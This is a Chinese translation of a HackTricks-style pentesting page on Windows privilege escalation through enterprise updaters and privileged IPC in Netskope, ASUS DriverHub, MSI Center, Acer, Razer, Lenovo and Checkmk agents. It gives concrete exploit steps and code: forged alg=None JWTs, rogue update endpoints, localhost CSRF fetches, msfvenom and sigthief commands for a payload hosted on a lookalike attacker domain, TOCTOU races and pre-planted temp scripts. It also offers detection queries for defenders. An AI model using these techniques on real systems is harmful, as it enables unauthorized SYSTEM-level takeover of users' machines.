# <span class="translation-source-anchor" id="abusing-enterprise-auto-updaters-and-privileged-ipc-eg-netskope-asus--msi"></span>滥用企业自动更新程序与特权 IPC（例如 Netskope、ASUS 和 MSI）

{{#include ../../banners/hacktricks-training.md}}

本页概述了一类 Windows 本地权限提升攻击链，这类攻击链存在于企业终端代理和更新程序中；它们提供易于利用的 IPC 接口和特权更新流程。一个典型示例是 R129 之前版本的 Windows 版 Netskope Client（CVE-2025-0309）， 在这种情况下，低权限用户可以诱使客户端向攻击者控制的服务器注册，然后发送恶意 MSI，由 SYSTEM 服务安装。<sup>[[1]](#references)[[2]](#references)[[5]](#references)</sup>

可用于攻击类似产品的关键思路：
- 滥用特权服务的 localhost IPC，强制其向攻击者的服务器重新注册或重新配置。
- 实现供应商的更新端点，提供恶意的受信任根 CA，并将更新程序指向恶意的“已签名”软件包。
- 绕过薄弱的签名者检查（CN 允许列表）、可选摘要标志和宽松的 MSI 属性。
- 如果 IPC 已“加密”，则从注册表中全局可读的计算机标识符推导密钥/IV。
- 如果服务通过映像路径/进程名称限制调用方，则可注入允许列表中的进程，或以挂起状态启动此类进程，再通过最小化的线程上下文补丁引导加载 DLL。

即使自定义本地 TCP 服务要求提供 PIN 或其他应用凭据，也应对其进行同等严格的身份验证和输入边界审查。将监听端口对应到其进程及有效服务帐户，然后检查实际部署的二进制文件/版本，并确认在将调用方控制的字段复制到固定缓冲区或用于构造子进程命令之前，是否进行了长度检查。[Microsoft 关于缓冲区溢出的指南](https://learn.microsoft.com/en-us/windows/win32/secbp/avoiding-buffer-overruns)说明了为什么未经检查的外部输入会对特权本机代码构成危险。仅凭环回监听器、硬编码凭据或进程名称，并不能证明存在内存损坏或 SYSTEM 权限执行；可达性、授权、代码路径和缓解措施仍是彼此独立的条件。例行枚举应保持被动，不要向运行中的服务发送可能导致崩溃的超长输入。

---
## <span class="translation-source-anchor" id="1-forcing-enrollment-to-an-attacker-server-via-localhost-ipc"></span>1) 通过 localhost IPC 强制将注册请求发送到攻击者的服务器

许多代理程序都包含一个用户模式 UI 进程，它通过 localhost TCP 使用 JSON 与 SYSTEM 服务通信。

在 Netskope 中观察到：
- UI：stAgentUI（低完整性）↔ 服务：stAgentSvc（SYSTEM）
- IPC 命令 ID 148：IDP_USER_PROVISIONING_WITH_TOKEN

利用流程：
1) 构造一个 JWT 注册令牌，使其声明可控制后端主机（例如 AddonUrl）。使用 alg=None，这样就无需签名。
2) 发送调用配置命令的 IPC 消息，并附上你的 JWT 和租户名称：

```json
{
  "148": {
    "idpTokenValue": "<JWT with AddonUrl=attacker-host; header alg=None>",
    "tenantName": "TestOrg"
  }
}
```

3) 服务随后会开始连接你的恶意服务器以进行注册/获取配置，例如：
- /v1/externalhost?service=enrollment
- /config/user/getbrandingbyemail

Notes:
- 如果调用方验证基于路径/名称，请从列入允许列表的供应商二进制文件发起请求（参见 §4）。<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="network-exposed-management-ipc"></span>暴露于网络的管理 IPC

此信任边界并不总是仅限于 localhost。在报告的 MyReport Updater 2.1.1 案例中，一个 `LocalSystem` 服务监听所有网络接口，并接受未经身份验证的 gRPC 配置更改，用于设置引用主机、端口和运行模式。远程攻击变体需要同时满足：能够访问网络监听器，以及服务能够向选定的引用地址发起出站访问。应将这些条件分别评估，不要与后续软件包流程能否越过文件写入边界混为一谈。<sup>[[16]](#references)</sup>

---
## <span class="translation-source-anchor" id="2-hijacking-the-update-channel-to-run-code-as-system"></span>2) 劫持更新通道，以 SYSTEM 身份运行代码

客户端连接到你的服务器后，实现预期的端点，并引导它获取攻击者的 MSI。典型流程如下：

1) /v2/config/org/clientconfig → 返回 JSON 配置，并将更新器间隔设得极短，例如：
```json
{
  "clientUpdate": { "updateIntervalInMin": 1 },
  "check_msi_digest": false
}
```
2) /config/ca/cert → 返回 PEM CA 证书。服务会将其安装到本地计算机的受信任根证书存储区。
3) /v2/checkupdate → 提供指向恶意 MSI 的元数据，并使用伪造的版本号。

绕过实际攻击中常见的检查：
- 签名者 CN 允许列表：服务可能只检查 Subject CN 是否等于“netSkope Inc”或“Netskope, Inc.”。你的恶意 CA 可以签发具有该 CN 的叶证书，并用其为 MSI 签名。
- CERT_DIGEST 属性：添加一个名为 CERT_DIGEST 的无害 MSI 属性。安装时不会强制校验。
- 可选的摘要强制校验：配置标志（例如 check_msi_digest=false）可禁用额外的加密验证。

结果：SYSTEM 服务会从
C:\ProgramData\Netskope\stAgent\data\*.msi
安装你的 MSI，AUTHORITY\SYSTEM并以 NT 身份<sup>[[1]](#references)[[2]](#references)</sup>执行任意代码。

规避补丁的启示：如果供应商的应对方式是允许少量“可信”域名，而不是通过加密方式验证更新来源，那么就要查找仍能让你操纵流量的供应商自有重定向器或反向代理。在 Netskope 的案例中，公开的后续研究表明，R129 时代的允许列表仍可通过 `rproxy.goskope.com` 滥用；该代理会转发由攻击者控制的 Azure App Service 内容。应将主机名允许列表视为减速带，而非信任边界。<sup>[[14]](#references)</sup>

另一种失效模式是**自洽但未经身份验证的软件包元数据**。在 MyReport 案例中，攻击者控制的引用地址提供了一个修改过的归档文件，而中间方在供应商的 MD5 摘要和大小响应到达更新器之前对其进行了篡改。这些值相符，只能验证响应的一致性，不能验证其来源于供应商；无需进行 MD5 碰撞。随后，调用方指定的安装目录使特权解压操作形成了一个文件写入边界。由此产生的 DLL 加载原语将在[将任意文件写入串联为 DLL 劫持](dll-hijacking/#chaining-an-arbitrary-file-write-into-a-missing-dll-hijack)一节中介绍。<sup>[[16]](#references)</sup>

---
## <span class="translation-source-anchor" id="3-forging-encrypted-ipc-requests-when-present"></span>3) 伪造加密的 IPC 请求（如果存在）

从 R127 开始，Netskope 将 IPC JSON 封装在一个看起来像 Base64 的 encryptData 字段中。逆向分析发现使用了 AES，密钥和 IV 根据注册表值派生，而这些值任何用户都可读取：
- 密钥 = HKLM\SOFTWARE\NetSkope\Provisioning\nsdeviceidnew
- IV  = HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProductID

攻击者可以复现加密过程，并以普通用户身份发送有效的加密命令。<sup>[[1]](#references)[[2]](#references)</sup> 一般建议：如果某个代理突然开始对其 IPC 进行“加密”，就检查 HKLM 下是否存在作为密钥材料的设备 ID、产品 GUID 或安装 ID。

---
## <span class="translation-source-anchor" id="4-bypassing-ipc-caller-allow-lists-pathname-checks"></span>4) 绕过 IPC 调用方允许列表（路径/名称检查）

某些服务会尝试通过解析 TCP 连接的 PID，并将映像路径/名称与 Program Files 下允许列表中的供应商二进制文件（例如 stagentui.exe、bwansvc.exe、epdlp.exe）进行比对，以验证对端身份。

两种实用的绕过方法：
- 向允许列表中的进程（例如 nsdiag.exe）注入 DLL，并从进程内部代理 IPC。
- 以挂起状态启动允许列表中的二进制文件，并在其中引导加载代理 DLL，无需使用 CreateRemoteThread（参见 §5），以满足驱动程序强制执行的防篡改规则。<sup>[[1]](#references)[[2]](#references)</sup>

---
## <span class="translation-source-anchor" id="5-tamper-protection-friendly-injection-suspended-process--ntcontinue-patch"></span>5) 兼容防篡改保护的注入：挂起进程 + NtContinue 补丁

产品通常会随附微型筛选器/OB 回调驱动程序（例如 Stadrv），以移除指向受保护进程的句柄上的危险权限：
- 进程：移除 PROCESS_TERMINATE、PROCESS_CREATE_THREAD、PROCESS_VM_READ、PROCESS_DUP_HANDLE、PROCESS_SUSPEND_RESUME
- 线程：仅允许 THREAD_GET_CONTEXT、THREAD_QUERY_LIMITED_INFORMATION、THREAD_RESUME、SYNCHRONIZE

一种遵守这些限制的可靠用户模式加载器：
1) 使用 CREATE_SUSPENDED 创建供应商二进制文件的进程。
2) 获取仍被允许的句柄：进程句柄具有 PROCESS_VM_WRITE | PROCESS_VM_OPERATION 权限，线程句柄具有 THREAD_GET_CONTEXT/THREAD_SET_CONTEXT 权限（或者，如果在已知 RIP 处修补代码，则只需 THREAD_RESUME）。
3) 将 ntdll!NtContinue（或其他较早且保证已映射的跳板）覆写为一个简短桩代码，该代码调用 LoadLibraryW 加载你的 DLL 路径，然后跳回。
4) 调用 ResumeThread，在进程内触发桩代码并加载你的 DLL。

由于你从未对已受保护的进程使用 PROCESS_CREATE_THREAD 或 PROCESS_SUSPEND_RESUME（该进程是由你创建的），因此符合驱动程序的策略。<sup>[[1]](#references)[[2]](#references)</sup>

---
## <span class="translation-source-anchor" id="6-practical-tooling"></span>6) 实用工具
- NachoVPN（Netskope 插件）可自动创建恶意 CA、签署恶意 MSI，并提供所需端点：/v2/config/org/clientconfig、/config/ca/cert、/v2/checkupdate。<sup>[[3]](#references)</sup>
- UpSkope 是一个自定义 IPC 客户端，可构造任意 IPC 消息（可选 AES 加密），并包含挂起进程注入功能，使消息源自允许列表中的二进制文件。<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="7-fast-triage-workflow-for-unknown-updateripc-surfaces"></span>7) 未知更新程序/IPC 接口的快速分诊流程

面对新的终端代理或主板“辅助”套件，通常只需快速检查一遍，就能判断它是否是有潜力的提权目标：<sup>[[6]](#references)</sup>

1) 枚举环回监听器，并将其映射到对应的供应商进程：

```powershell
Get-NetTCPConnection -State Listen |
  Where-Object {$_.LocalAddress -in @('127.0.0.1', '::1', '0.0.0.0', '::')} |
  Select-Object LocalAddress,LocalPort,OwningProcess,
    @{n='Process';e={(Get-Process -Id $_.OwningProcess -ErrorAction SilentlyContinue).Path}}
```

2) 枚举候选命名管道：

```powershell
[System.IO.Directory]::GetFiles("\\.\pipe\") | Select-String -Pattern 'asus|msi|razer|acer|agent|update'
```

3) 挖掘基于注册表的路由数据，这些数据由基于插件的 IPC 服务器使用：

```powershell
Get-ChildItem 'HKLM:\SOFTWARE\WOW6432Node\MSI\MSI Center\Component' |
  Select-Object PSChildName
```

4) 先从用户模式客户端提取端点名称、JSON 键和命令 ID。打包后的 Electron/.NET 前端经常会泄露完整架构：

```powershell
Select-String -Path 'C:\Program Files\Vendor\**\*.js','C:\Program Files\Vendor\**\*.dll' `
  -Pattern '127.0.0.1|localhost|UpdateApp|checkupdate|NamedPipe|LaunchProcess|Origin'
```

5) 寻找真正的信任判定逻辑，而不只是最终启动进程的代码路径：

```powershell
Select-String -Path 'C:\Program Files\Vendor\**\*.exe','C:\Program Files\Vendor\**\*.dll','C:\Program Files\Vendor\**\*.js' `
  -Pattern 'WinVerifyTrust|CryptQueryObject|Origin|Referer|Subject|CN=|ExecuteTask|LaunchProcess|CreateProcessAsUser'
```

值得优先关注的模式：
- 使用 `CryptQueryObject`/证书解析却不调用 `WinVerifyTrust`，通常意味着程序把“证书存在”当成了“证书可信”，从而可以克隆证书或利用其他伪造签名者的技巧。
- 对 `Origin`、`Referer`、下载 URL、进程名或签名者 CN 进行子串/后缀检查并不构成身份验证。`contains(".vendor.com")` 通常可被攻击者控制的仿冒域名利用。
- 如果低权限 GUI 判定“文件可信”，而 SYSTEM 代理仅使用该判定结果，那么修补或重新实现客户端 DLL/JS 往往就能彻底绕过这道边界（Razer 式的验证分离）。
- 如果代理将载荷复制到 `%TEMP%`/`C:\Windows\Temp`，随后又从该路径进行验证或安排执行，应立即测试 TOCTOU 替换窗口，并检查是否存在暴露了检查更弱的 `ExecuteTask()` 包装器的同级插件模块。<sup>[[6]](#references)</sup>

对于大量使用命名管道的目标，PipeViewer 能快速发现 DACL 配置薄弱和可远程访问的管道，让你在深入逆向协议前先掌握情况。<sup>[[11]](#references)</sup>

如果目标仅通过 PID、映像路径或进程名验证调用方，应将其视为障碍而非安全边界：注入合法客户端，或通过允许列表中的进程建立连接，往往就足以通过服务器的检查。关于命名管道，[此页面详细介绍了客户端模拟和管道滥用](named-pipe-client-impersonation.md)。

对于特权**清理或还原代理**，除了管道 ACL，也要检查路径信任边界。即使服务可执行文件及其安装目录受到保护，低权限调用方仍可能在共享目录中选择还原目标，或重命名暂存的备份文件。请分别确认：调用方能否访问还原命令、能否修改确切的暂存输入文件或文件名、代理是否以更高权限运行，以及其还原操作是否确实会写入所选的受保护路径。仅有可写的暂存目录或可读取的管道，并不能证明存在任意特权写入；目标路径映射和服务行为需要通过代码审查或受控测试来确认。被动枚举期间不要调用未知的清理命令，因为它可能会删除用户文件。

---
## <span class="translation-source-anchor" id="8-modular-add-in-brokers-authenticated-only-by-vendor-signatures-lenovo-vantage-pattern"></span>8) 仅通过供应商签名进行身份验证的模块化插件代理（Lenovo Vantage 模式）

值得留意的一种较新变体是**已签名客户端 RPC 代理**：一个低权限的 Lenovo 签名桌面进程与 SYSTEM 服务通信，而服务会将 JSON 命令路由到 `%ProgramData%` 下由 XML 描述的一组插件。一旦在**任何受认可的已签名客户端内部**实现代码执行，每个 `runas="system"` 契约都会成为你的攻击面。<sup>[[15]](#references)</sup>

Lenovo Vantage 研究中观察到的高价值原语：
- **因为调用方由供应商签名就信任它**：研究人员将一个 Lenovo 签名的 EXE 复制到可写目录，并利用 DLL 侧加载（`profapi.dll`）满足条件，使任意代码在服务原本就信任的客户端内部运行，从而进入经过身份验证的上下文。
- **基于清单的攻击面发现**：加载项在 `C:\ProgramData\Lenovo\Vantage\Addins\*.xml` 下声明；多个契约以 `SYSTEM` 身份运行，因此枚举这些清单通常比逆向分析代理本身更快地揭示真正的高权限操作。
- **已通过身份验证的通道背后的逐命令漏洞**：进入受信任客户端后，公开研究发现更新/安装操作中存在路径遍历和竞争条件、特权设置数据库中的原始 SQL 滥用，以及基于子字符串的注册表路径检查漏洞，这些漏洞允许在预期配置单元之外写入数据。

对目标进行有效侦察：

```powershell
Get-ChildItem "$env:ProgramData\Lenovo\Vantage\Addins" -Filter *.xml |
  Select-String -Pattern 'runas="system"|<name>|<namespace>'
```

```powershell
Select-String -Path 'C:\Program Files\Lenovo\**\*.dll','C:\Program Files\Lenovo\**\*.exe' `
  -Pattern 'contract|command|payload|DeleteTable|DeleteSetting|Set-KeyChildren|DownloadAndInstallAppComponent|InstallOnly'
```

实用建议：每当某个辅助工具套件暴露一个代理，由它先验证**调用方进程**，再将请求分发到数十个插件/加载项命令时，不要在绕过入口处的信任检查后就此止步。导出清单/契约表，并分别对每个高权限操作进行模糊测试；已通过身份验证的通道通常会掩盖多个第二阶段漏洞。

---
## <span class="translation-source-anchor" id="1-browser-to-localhost-csrf-against-privileged-http-apis-asus-driverhub"></span>1) 针对特权 HTTP API 的浏览器到 localhost CSRF（ASUS DriverHub）

DriverHub 附带一个用户模式 HTTP 服务（ADU.exe），运行在 127.0.0.1:53000，且要求浏览器请求来自 https://driverhub.asus.com. 来源筛选器只会对 Origin 标头以及 `/asus/v1.0/*` 暴露的下载 URL 执行 `string_contains(".asus.com")` 检查。因此，任何攻击者控制的主机（例如 `https://driverhub.asus.com.attacker.tld`）都会通过检查，并能通过 JavaScript 发出更改状态的请求。<sup>[[6]](#references)</sup>另请参阅 [CSRF 基础知识](../../pentesting-web/csrf-cross-site-request-forgery.md)，了解其他绕过模式。

实用流程：
1) 注册一个包含 `.asus.com` 的域名，并在其上托管恶意网页。
2) 使用 `fetch` 或 XHR 调用 `http://127.0.0.1:53000` 上的特权端点（例如 `Reboot`、`UpdateApp`）。
3) 发送处理程序所需的 JSON 请求体——下方的压缩前端 JS 显示了其架构。

```javascript
fetch("http://127.0.0.1:53000/asus/v1.0/Reboot", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ Event: [{ Cmd: "Reboot" }] })
});
```

即使是下方展示的 PowerShell CLI，只要将 Origin 标头伪装成受信任值，也能成功：

```powershell
Invoke-WebRequest -Uri "http://127.0.0.1:53000/asus/v1.0/Reboot" -Method Post \
  -Headers @{Origin="https://driverhub.asus.com"; "Content-Type"="application/json"} \
  -Body (@{Event=@(@{Cmd="Reboot"})}|ConvertTo-Json)
```

因此，任何访问攻击者网站的浏览器都会触发一次点击（或通过 `onload` 实现零点击）的本地 CSRF，驱动一个 SYSTEM 辅助程序。

---
## <span class="translation-source-anchor" id="2-insecure-code-signing-verification--certificate-cloning-asus-updateapp"></span>2) 不安全的代码签名验证与证书克隆（ASUS UpdateApp）

`/asus/v1.0/UpdateApp` 会下载 JSON 请求体中指定的任意可执行文件，并将其缓存在 `C:\ProgramData\ASUS\AsusDriverHub\SupportTemp`。下载 URL 验证沿用了相同的子字符串逻辑，因此 `http://updates.asus.com.attacker.tld:8000/payload.exe` 会被接受。下载完成后，ADU.exe 仅检查 PE 文件是否包含签名，以及 Subject 字符串是否与 ASUS 匹配，然后便运行该文件——不会调用 `WinVerifyTrust`，也不会验证证书链。

要将此流程武器化：
1) 创建一个载荷（例如 `msfvenom -p windows/exec CMD=notepad.exe -f exe -o payload.exe`）。
2) 将 ASUS 的签名者克隆到其中（例如 `python sigthief.py -i ASUS-DriverHub-Installer.exe -t payload.exe -o pwn.exe`）。
3) 将 `pwn.exe` 托管在一个仿冒 `.asus.com` 的域名上，并通过上文所述的浏览器 CSRF 触发 UpdateApp。

由于 Origin 和 URL 筛选器都基于子字符串，而签名者检查只比较字符串，DriverHub 会在其提升后的上下文中拉取并执行攻击者的二进制文件。<sup>[[6]](#references)</sup>

---
## <span class="translation-source-anchor" id="1-toctou-inside-updater-copyexecute-paths-msi-center-cmd_autoupdatesdk"></span>1) 更新程序复制/执行路径中的 TOCTOU（MSI Center CMD_AutoUpdateSDK）

MSI Center 的 SYSTEM 服务公开了一种 TCP 协议，每个帧的格式为 `4-byte ComponentID || 8-byte CommandID || ASCII arguments`。核心组件（组件 ID `0f 27 00 00`）包含 `CMD_AutoUpdateSDK = {05 03 01 08 FF FF FF FC}`。其处理程序会：
1) 将提供的可执行文件复制到 `C:\Windows\Temp\MSI Center SDK.exe`。
2) 通过 `CS_CommonAPI.EX_CA::Verify` 验证签名（证书主题必须等于“MICRO-STAR INTERNATIONAL CO., LTD.”，且 `WinVerifyTrust` 必须验证成功）。
3) 创建一个计划任务，以 SYSTEM 身份使用攻击者控制的参数运行临时文件。

在验证与 `ExecuteTask()` 之间，复制的文件并未被锁定。攻击者可以：
- 发送指向合法 MSI 签名二进制文件的帧 A（确保签名检查通过并将任务加入队列）。
- 通过反复发送指向恶意载荷的帧 B 与之竞争，在验证完成后立即覆盖 `MSI Center SDK.exe`。

计划任务触发时，会以 SYSTEM 身份执行被覆盖的载荷，尽管验证的是原始文件。可靠的利用方式是使用两个 goroutine/线程不断发送 CMD_AutoUpdateSDK，直到抢占 TOCTOU 窗口。<sup>[[6]](#references)</sup>

---
## <span class="translation-source-anchor" id="2-abusing-custom-system-level-ipc--impersonation-msi-center--acer-control-centre"></span>2) 滥用自定义 SYSTEM 级 IPC 和模拟（MSI Center + Acer Control Centre）

### <span class="translation-source-anchor" id="msi-center-tcp-command-sets"></span>MSI Center TCP 命令集
- `MSI.CentralServer.exe` 加载的每个插件/DLL 都会获得一个组件 ID，该 ID 存储在 `HKLM\SOFTWARE\MSI\MSI_CentralServer` 下。帧的前 4 个字节用于选择该组件，使攻击者能够将命令路由到任意模块。
- 插件可以定义自己的任务运行器。`Support\API_Support.dll` 提供 `CMD_Common_RunAMDVbFlashSetup = {05 03 01 08 01 00 03 03}`，并直接调用 `API_Support.EX_Task::ExecuteTask()`，**不进行签名验证** ——任何本地用户都可以指定 `C:\Users\<user>\Desktop\payload.exe`，从而稳定地以 SYSTEM 身份执行程序。
- 使用 Wireshark 嗅探环回流量，或在 dnSpy 中分析 .NET 二进制文件，可以快速揭示组件与命令之间的映射；随后即可使用自定义 Go/Python 客户端重放帧。<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="acer-control-centre-named-pipes--impersonation-levels"></span>Acer Control Centre 命名管道与模拟级别
- `ACCSvc.exe`（SYSTEM）公开了 `\\.\pipe\treadstone_service_LightMode`，其自主访问控制列表允许远程客户端连接（例如 `\\TARGET\pipe\treadstone_service_LightMode`）。发送带有文件路径的命令 ID `7` 会调用该服务的进程创建例程。
- 客户端库会将一个魔术终止字节（113）与参数一起序列化。使用 Frida/`TsDotNetLib` 进行动态插桩（插桩技巧请参阅[逆向工程工具与基本方法](../../reversing/reversing-tools-basic-methods/README.md)），可以发现原生处理程序会将此值映射为 一个 `SECURITY_IMPERSONATION_LEVEL` 和完整性 SID，然后再调用 `CreateProcessAsUser`。
- 将 113（`0x71`）替换为 114（`0x72`），即可进入通用分支，该分支保留完整的 SYSTEM 令牌，并设置高完整性 SID（`S-1-16-12288`）。因此，生成的二进制文件会以不受限制的 SYSTEM 身份运行，无论在本地还是跨机器均如此。
- 将此问题与公开的安装程序标志（`Setup.exe -nocheck`）结合起来，即使在实验室虚拟机上也能部署 ACC，并在没有厂商硬件的情况下测试该管道。<sup>[[6]](#references)</sup>

这些 IPC 漏洞凸显了本地主机服务必须执行双向身份验证（ALPC SID、`ImpersonationLevel=Impersonation` 筛选器、令牌筛选），也说明每个模块的“运行任意二进制文件”辅助程序都必须采用相同的签名验证。

---
## <span class="translation-source-anchor" id="3-comipc-elevator-helpers-backed-by-weak-user-mode-validation-razer-synapse-4"></span>3) 由用户模式验证薄弱环节保护的 COM/IPC“电梯”辅助程序（Razer Synapse 4）

Razer Synapse 4 为这类问题增添了另一种实用模式：低权限用户可以请求 COM 辅助程序通过 `RzUtility.Elevator` 启动进程，而信任判定委托给用户模式 DLL（`simple_service.dll`），并未在特权边界内得到可靠执行。

观察到的利用路径：
- 实例化 COM 对象 `RzUtility.Elevator`。
- 调用 `LaunchProcessNoWait(<path>, "", 1)` 请求提升权限启动。
- 在公开的 PoC 中，发出请求前会补丁移除 `simple_service.dll` 中的 PE 签名检查，因此可以启动攻击者任意指定的可执行文件。<sup>[[6]](#references)[[10]](#references)</sup>

最简 PowerShell 调用：

```powershell
$com = New-Object -ComObject 'RzUtility.Elevator'
$com.LaunchProcessNoWait("C:\Users\Public\payload.exe", "", 1)
```

一般经验：逆向分析“辅助程序”套件时，不要只检查本地主机 TCP 或命名管道。还要检查名称中包含 `Elevator`、`Launcher`、`Updater` 或 `Utility` 等字样的 COM 类，然后确认特权服务是否自行验证目标二进制文件，还是仅仅信任由可修补的用户模式客户端 DLL 计算出的结果。这种模式不只存在于 Razer：任何由高权限代理使用低权限一侧提供的允许/拒绝判定的分离式设计，都可能成为权限提升攻击面。


---
## <span class="translation-source-anchor" id="predictable-temp-script-execution-during-msi-repair-checkmk-agent--cve-2024-0670"></span>MSI 修复期间执行可预测的临时脚本（Checkmk Agent / CVE-2024-0670）

一些 Windows 代理仍通过在 `C:\Windows\Temp` 中写入临时 `.cmd` 文件，并以 `SYSTEM` 身份执行，来实现特权操作。如果文件名可预测，且服务不能安全地重新创建现有文件，低权限用户就可以预先创建未来将用到的临时文件并将其设为**只读**，从而让特权进程执行攻击者控制的内容，而不是自己的脚本。

在存在漏洞的 Checkmk Agent 版本中观察到：
- 临时文件模式：`cmk_all_<PID>_1.cmd`
- 受影响分支：`2.0.0`、`2.1.0`、`2.2.0`
- 触发方式：对缓存的代理程序包执行 MSI **修复** <sup>[[8]](#references)[[9]](#references)</sup>

实用工作流：
1. 根据当前进程 ID 或正在运行的代理进程 PID，估算一个合理的 PID 范围。
2. 编写简短的 **ASCII** `.cmd` 负载（使用 `Set-Content -Encoding Ascii` 或 `cmd.exe` 重定向；避免为批处理文件输出 UTF-16 格式的 PowerShell 内容）。
3. 在候选范围内批量创建 `C:\Windows\Temp\cmk_all_<PID>_1.cmd`，并将每个文件设为只读。
4. 触发缓存 MSI 的修复，使特权服务尝试重新生成临时脚本，然后执行它。<sup>[[7]](#references)</sup>

```powershell
Set-Content -Path C:\ProgramData\payload.cmd -Encoding Ascii -Value "@echo off`nwhoami > C:\ProgramData\proof.txt"
1..10000 | ForEach-Object {
  Copy-Item C:\ProgramData\payload.cmd "C:\Windows\Temp\cmk_all_${_}_1.cmd"
  Set-ItemProperty "C:\Windows\Temp\cmk_all_${_}_1.cmd" -Name IsReadOnly -Value $true
}
```

如果易受攻击的产品是通过 Windows Installer 安装的，请先将 `C:\Windows\Installer` 下名称看似随机的缓存 MSI 映射回产品名称，再触发修复：<sup>[[7]](#references)</sup>

```powershell
Get-ChildItem "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Installer\UserData\S-1-5-18\Products\*\InstallProperties" |
  ForEach-Object {
    $p = Get-ItemProperty $_.PSPath
    [PSCustomObject]@{Name=$p.DisplayName; Pkg=$p.LocalPackage}
  } | Where-Object Name -like "*Check MK Agent*"

msiexec /fa C:\Windows\Installer\<cached-agent>.msi
```

操作说明：
- 当非交互式 WinRM shell 中的 `msiexec /fa` 失败，而你需要判断现有桌面会话或断开连接的会话是否能正确触发修复时，`qwinsta` 很有用。<sup>[[7]](#references)</sup>
- 这一模式也适用于其他端点代理和更新程序：它们会**在所有用户均可写的位置暂存临时脚本，之后再以 SYSTEM 身份执行**。请检查名称是否可预测、是否缺少排他创建语义，以及能否按需触发修复/更新流程。

### <span class="translation-source-anchor" id="interactive-installer-repair-and-privileged-console"></span>交互式安装程序修复与特权控制台

PDF24 Creator 11.15.1 展示了另一种 MSI 修复风险：修复期间，其打印机安装自定义操作可能会以 SYSTEM 权限启动一个可见控制台。供应商在 11.15.2 版中更改了 MSI 安装程序，以解决这一行为。较旧的产品版本只能作为初步排查线索。请检查已注册或可访问的 MSI 软件包、该用户是否能发起修复、是否存在易受攻击的自定义操作和日志文件延迟，以及交互式桌面是否会显示该控制台。报告中使用了针对 `faxPrnInst.log` 的 oplock；普通的文件可写权限并不是唯一的访问条件。非交互式 shell、无法访问的软件包或已修补的安装程序都可能中断这一攻击链。此问题不依赖 `AlwaysInstallElevated`，也不同于替换名称可预测的临时脚本。

---
## <span class="translation-source-anchor" id="remote-supply-chain-hijack-via-weak-updater-validation-wingup--notepad"></span>通过更新程序验证薄弱实施远程供应链劫持（WinGUp / Notepad++）

2025 年 6 月至 2025 年 12 月期间，入侵 Notepad++ 更新流程背后托管基础设施的攻击者，向选定受害者定向发送了恶意清单。基于旧版 WinGUp 的更新程序未能完整验证更新的真实性，因此恶意 XML 响应可以将客户端重定向到攻击者控制的 URL。由于客户端接受 HTTPS 内容时，既未强制验证可信证书链，也未验证所下载安装程序的有效 PE 签名，受害者因此下载并执行了植入木马的 NSIS `update.exe`。<sup>[[12]](#references)[[13]](#references)</sup>

攻击流程（无需本地漏洞利用）：
1. **拦截基础设施**：入侵 CDN/托管服务，并在响应更新检查时提供指向恶意下载 URL 的攻击者元数据。
2. **植入木马的 NSIS**：安装程序会下载并执行有效载荷，同时滥用两条执行链：
   - **自带已签名二进制文件并实施 DLL 侧载**：捆绑已签名的 Bitdefender `BluetoothService.exe`，并在其搜索路径中放置恶意 `log.dll`。已签名的二进制文件运行时，Windows 会侧载 `log.dll`；该 DLL 会解密并以反射方式加载 Chrysalis 后门（使用 Warbird 保护和 API 哈希来阻碍静态检测）。
   - **脚本化 shellcode 注入**：NSIS 会执行一段已编译的 Lua 脚本，该脚本使用 Win32 API（例如 `EnumWindowStationsW`）注入 shellcode 并部署 Cobalt Strike Beacon。<sup>[[12]](#references)</sup>

适用于任何自动更新程序的加固/检测要点：
- 强制对下载的安装程序进行**证书与签名验证**（固定供应商签名者，拒绝 CN/证书链不匹配的情况），并对更新清单本身进行签名（例如使用 XMLDSig）。除非经过验证，否则应阻止由清单控制的重定向。
- 将**自带已签名二进制文件进行 DLL 侧载**作为下载后的检测切入点：当已签名的供应商 EXE 从其规范安装路径之外加载 DLL（例如 Bitdefender 从 Temp/Downloads 加载 `log.dll`），以及更新程序从临时目录放置或执行非供应商签名的安装程序时，发出警报。
- 监控此攻击链中观察到的**恶意软件特定痕迹**（可作为通用排查切入点）：互斥体 `Global\Jdhfv_1.0.1`、异常的 `gup.exe` 写入 `%TEMP%`，以及由 Lua 驱动的 shellcode 注入阶段。
- Notepad++ 从 v8.8.9 起加强了 WinGUp：现在会对返回的 XML 进行签名（XMLDSig），较新的版本还会强制验证下载的安装程序的证书和签名，而不再只信任传输过程。<sup>[[13]](#references)</sup>

<details>
<summary>Cortex XDR XQL – Bitdefender 签名 EXE 侧载 <code>log.dll</code> (T1574.001)</summary>

```sql
// Identifies Bitdefender-signed processes loading log.dll outside vendor paths
config case_sensitive = false
| dataset = xdr_data
| fields actor_process_signature_vendor, actor_process_signature_product, action_module_path, actor_process_image_path, actor_process_image_sha256, agent_os_type, event_type, event_id, agent_hostname, _time, actor_process_image_name
| filter event_type = ENUM.LOAD_IMAGE and agent_os_type = ENUM.AGENT_OS_WINDOWS
| filter actor_process_signature_vendor contains "Bitdefender SRL" and action_module_path contains "log.dll"
| filter actor_process_image_path not contains "Program Files\\Bitdefender"
| filter not actor_process_image_name in ("eps.rmm64.exe", "downloader.exe", "installer.exe", "epconsole.exe", "EPHost.exe", "epintegrationservice.exe", "EPPowerConsole.exe", "epprotectedservice.exe", "DiscoverySrv.exe", "epsecurityservice.exe", "EPSecurityService.exe", "epupdateservice.exe", "testinitsigs.exe", "EPHost.Integrity.exe", "WatchDog.exe", "ProductAgentService.exe", "EPLowPrivilegeWorker.exe", "Product.Configuration.Tool.exe", "eps.rmm.exe")
```

</details>

<details>
<summary>Cortex XDR XQL – <code>gup.exe</code> 启动非 Notepad++ 安装程序</summary>

```sql
config case_sensitive = false
| dataset = xdr_data
| filter event_type = ENUM.PROCESS and event_sub_type = ENUM.PROCESS_START and _product = "XDR agent" and _vendor = "PANW"
| filter lowercase(actor_process_image_name) = "gup.exe" and actor_process_signature_status not in (null, ENUM.UNSUPPORTED, ENUM.FAILED_TO_OBTAIN ) and action_process_signature_status not in (null, ENUM.UNSUPPORTED, ENUM.FAILED_TO_OBTAIN )
| filter lowercase(action_process_image_name) ~= "(npp[\.\d]+?installer)"
| filter action_process_signature_status != ENUM.SIGNED or lowercase(action_process_signature_vendor) != "notepad++"
```

</details>

